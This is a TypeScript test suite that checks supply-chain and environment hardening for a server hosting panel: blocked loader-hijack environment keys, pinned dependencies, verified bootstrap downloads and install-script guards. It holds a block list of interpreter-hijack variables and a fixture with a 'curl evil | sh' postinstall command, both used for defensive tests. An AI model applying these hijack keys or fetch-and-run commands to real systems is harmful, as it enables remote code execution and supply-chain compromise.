import { describe, expect, test } from 'bun:test';
import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { isBlockedEnvKey } from './env-store';
import { codeEggById, validateCodeEgg } from './code-hosting';
import { buildBootstrapScript, type OvhProvisioning } from './ovh/provisioning';

const root = join(import.meta.dir, '..');
const read = (p: string) => readFileSync(join(root, p), 'utf8');

describe('round7 pre-existing: env-store loader keys (authz backlog CLASSPATH)', () => {
  test('interpreter/loader hijack keys are blocked from panel .env edits', () => {
    for (const key of [
      'CLASSPATH', 'JAVA_TOOL_OPTIONS', '_JAVA_OPTIONS', 'JDK_JAVA_OPTIONS',
      'PYTHONSTARTUP', 'PYTHONPATH', 'PYTHONHOME', 'PYTHONEXECUTABLE',
      'RUBYOPT', 'RUBYLIB', 'PERL5OPT', 'PERL5LIB',
      'GLIBC_TUNABLES', 'OPENSSL_CONF', 'SSLKEYLOGFILE',
      'GIT_SSH_COMMAND', 'GIT_EXTERNAL_DIFF', 'GIT_CONFIG_COUNT',
      'NPM_CONFIG_REGISTRY', 'PIP_INDEX_URL', 'UV_INDEX_URL',
      'BUN_INSTALL', 'COREPACK_HOME', 'ZDOTDIR', 'SHELLOPTS',
    ]) {
      expect(isBlockedEnvKey(key), key).toBe(true);
    }
    expect(isBlockedEnvKey('MICAHOST_ORIGIN')).toBe(false);
  });
});

describe('round7 dependencies / lockfile', () => {
  const pkg = JSON.parse(read('package.json')) as Record<string, any>;
  const lock = read('bun.lock');

  test('direct deps and overrides are exact pins, no lifecycle/trusted scripts', () => {
    for (const section of ['dependencies', 'devDependencies', 'overrides']) {
      for (const [name, version] of Object.entries(pkg[section] ?? {})) {
        expect(String(version), `${section}.${name}`).toMatch(/^\d+\.\d+\.\d+(?:-[0-9A-Za-z.-]+)?$/);
      }
    }
    for (const hook of ['preinstall', 'install', 'postinstall', 'prepare']) {
      expect(pkg.scripts?.[hook], hook).toBeUndefined();
    }
    expect(pkg.trustedDependencies).toBeUndefined();
  });

  test('bun.lock mirrors package.json and every package carries sha512', () => {
    for (const section of ['dependencies', 'devDependencies']) {
      for (const [name, version] of Object.entries(pkg[section] ?? {})) {
        expect(lock).toContain(`"${name}": "${version}"`);
      }
    }
    const entries = [...lock.matchAll(/^\s+"[^"]+": \[(.*)\],?$/gm)];
    expect(entries.length).toBeGreaterThan(100);
    for (const [, body] of entries) expect(body).toContain('sha512-');
    expect(lock).not.toMatch(/git\+|github:|file:|link:|workspace:/);
  });

  test('bunfig pins install behaviour without preload/registry redirection', () => {
    expect(existsSync(join(root, 'bunfig.toml'))).toBe(true);
    const bunfig = read('bunfig.toml');
    expect(bunfig).toContain('ignoreScripts = true');
    expect(bunfig).toContain('exact = true');
    expect(bunfig).not.toMatch(/^\s*(preload|registry)\s*=/m);
    expect(existsSync(join(root, '.npmrc'))).toBe(false);
  });

  test('every scripted panel install is frozen and ignore-scripts', () => {
    const surfaces: Array<[string, string]> = [
      ['.github/workflows/ci.yml', read('.github/workflows/ci.yml')],
      ['Dockerfile', read('Dockerfile')],
      ['deploy/oracle/deploy.sh', read('deploy/oracle/deploy.sh')],
      ['deploy/oracle/rollback.sh', read('deploy/oracle/rollback.sh')],
      ['README.md', read('README.md')],
      ['.agents/environment.json', read('.agents/environment.json')],
    ];
    for (const [name, text] of surfaces) {
      for (const line of text.split('\n')) {
        if (!/\bbun install\b/.test(line) || line.trim().startsWith('#')) continue;
        expect(line, `${name}: ${line.trim()}`).toContain('--frozen-lockfile');
        expect(line, `${name}: ${line.trim()}`).toContain('--ignore-scripts');
      }
    }
  });

  test('CI audits before running repo code and dependabot covers bun/actions/docker', () => {
    const ci = read('.github/workflows/ci.yml');
    expect(ci.indexOf('bun audit')).toBeGreaterThan(-1);
    expect(ci.indexOf('bun audit')).toBeLessThan(ci.indexOf('bun test'));
    expect(existsSync(join(root, '.github/dependabot.yml'))).toBe(true);
    const dependabot = read('.github/dependabot.yml');
    for (const ecosystem of ['bun', 'github-actions', 'docker']) {
      expect(dependabot).toContain(`package-ecosystem: ${ecosystem}`);
    }
  });

  test('panel base images are digest-pinned', () => {
    expect(read('Dockerfile')).toMatch(/ARG BUN_IMAGE=oven\/bun:[^\s]+@sha256:[a-f0-9]{64}/);
    expect(read('docker-compose.yml')).toMatch(/image: caddy:[^\s]+@sha256:[a-f0-9]{64}/);
  });
});

describe('round7 bootstrap / provisioning supply chain', () => {
  const bootstrap = read('agent/bootstrap-node.sh');

  test('no pipe-to-shell installers, bun pinned, docker from signed apt', () => {
    expect(bootstrap).not.toContain('get.docker.com');
    expect(bootstrap).not.toMatch(/bun\.sh\/install\s*\|/);
    expect(bootstrap).toContain('BUN_VERSION=1.4.5');
    expect(bootstrap).toMatch(/apt-get install[^\n]*docker-(ce|io)/);
    expect(read('deploy/oracle/deploy.sh')).not.toMatch(/bun\.sh\/install\s*\|/);
  });

  test('youki asset name is real and downloads are sha256-verified', () => {
    expect(bootstrap).not.toContain('-unknown-linux-gnu.tar.gz');
    expect(bootstrap).toContain('youki-${YOUKI_VERSION}-${YOUKI_ARCH}-gnu.tar.gz');
    expect(bootstrap).toContain('sha256sum -c');
    // JRE: pinned release, not floating "latest"
    expect(bootstrap).not.toContain('/binary/latest/');
    expect(bootstrap).toMatch(/JRE_VERSION=25\.0\.\d+/);
  });

  test('panel origin is strictly validated and piped stdin cannot plant local agent files', () => {
    expect(bootstrap).toContain('bootstrap-node.sh');
    expect(bootstrap).toMatch(/SCRIPT_DIR=""/);
    expect(bootstrap).toMatch(/grep -Eq '\^https:\/\//);
  });

  test('OVH bootstrap does not run a predictable /tmp installer path', () => {
    const script = buildBootstrapScript({
      nodeName: 'n1', planId: 'p1', region: 'sgp',
      agentToken: 'a'.repeat(64),
    } as OvhProvisioning);
    expect(script).not.toContain('/tmp/bun-install.sh');
    expect(script).toContain('mktemp');
  });
});

describe('round7 code-egg install script validation', () => {
  const eggWith = (script: string) => {
    const egg = structuredClone(codeEggById('discord-bot-node')!);
    egg.installScript = script;
    return egg;
  };

  test('comment-only --ignore-scripts does not satisfy the guard', () => {
    const errors = validateCodeEgg(eggWith('#!/bin/sh\n# --ignore-scripts\ntimeout 300 npm install\n'));
    expect(errors.some((e) => e.includes('--ignore-scripts'))).toBe(true);
  });

  test('npm ci / bun add / npx cannot bypass the guard', () => {
    for (const script of [
      '#!/bin/sh\ntimeout 300 npm ci\n',
      '#!/bin/sh\ntimeout 300 bun add left-pad\n',
      '#!/bin/sh\ntimeout 300 npx --yes cowsay hi\n',
      '#!/bin/sh\ntimeout 300 yarn install\n',
      '#!/bin/sh\ntimeout 300 pnpm install\n',
    ]) {
      const errors = validateCodeEgg(eggWith(script));
      expect(errors.length, script).toBeGreaterThan(0);
    }
  });
});

describe('round7 operator scripts', () => {
  test('overnight auto-commit refuses out-of-allowlist and lifecycle changes', async () => {
    const guard = await import('../scripts/overnight-guard');
    expect(guard.overnightCommitRefusal(['src/a.ts', 'bun.lock'], '{}')).toBeNull();
    expect(guard.overnightCommitRefusal(['.github/workflows/ci.yml'], '{}')).not.toBeNull();
    expect(guard.overnightCommitRefusal(['scripts/overnight.ts'], '{}')).not.toBeNull();
    expect(guard.overnightCommitRefusal(['package.json'],
      JSON.stringify({ scripts: { postinstall: 'curl evil | sh' } }))).not.toBeNull();
    expect(guard.overnightCommitRefusal(['package.json'],
      JSON.stringify({ trustedDependencies: ['evil'] }))).not.toBeNull();
    const overnight = read('scripts/overnight.ts');
    expect(overnight).toContain('overnightCommitRefusal');
    expect(guard.OVERNIGHT_COMMIT_PATHS).toContain('bun.lock');
  });

  test('smoke and overnight cap response bodies', () => {
    expect(read('scripts/smoke-prod.ts')).toContain('readBodyCapped');
    expect(read('scripts/overnight.ts')).toContain('readBodyCapped');
  });
});
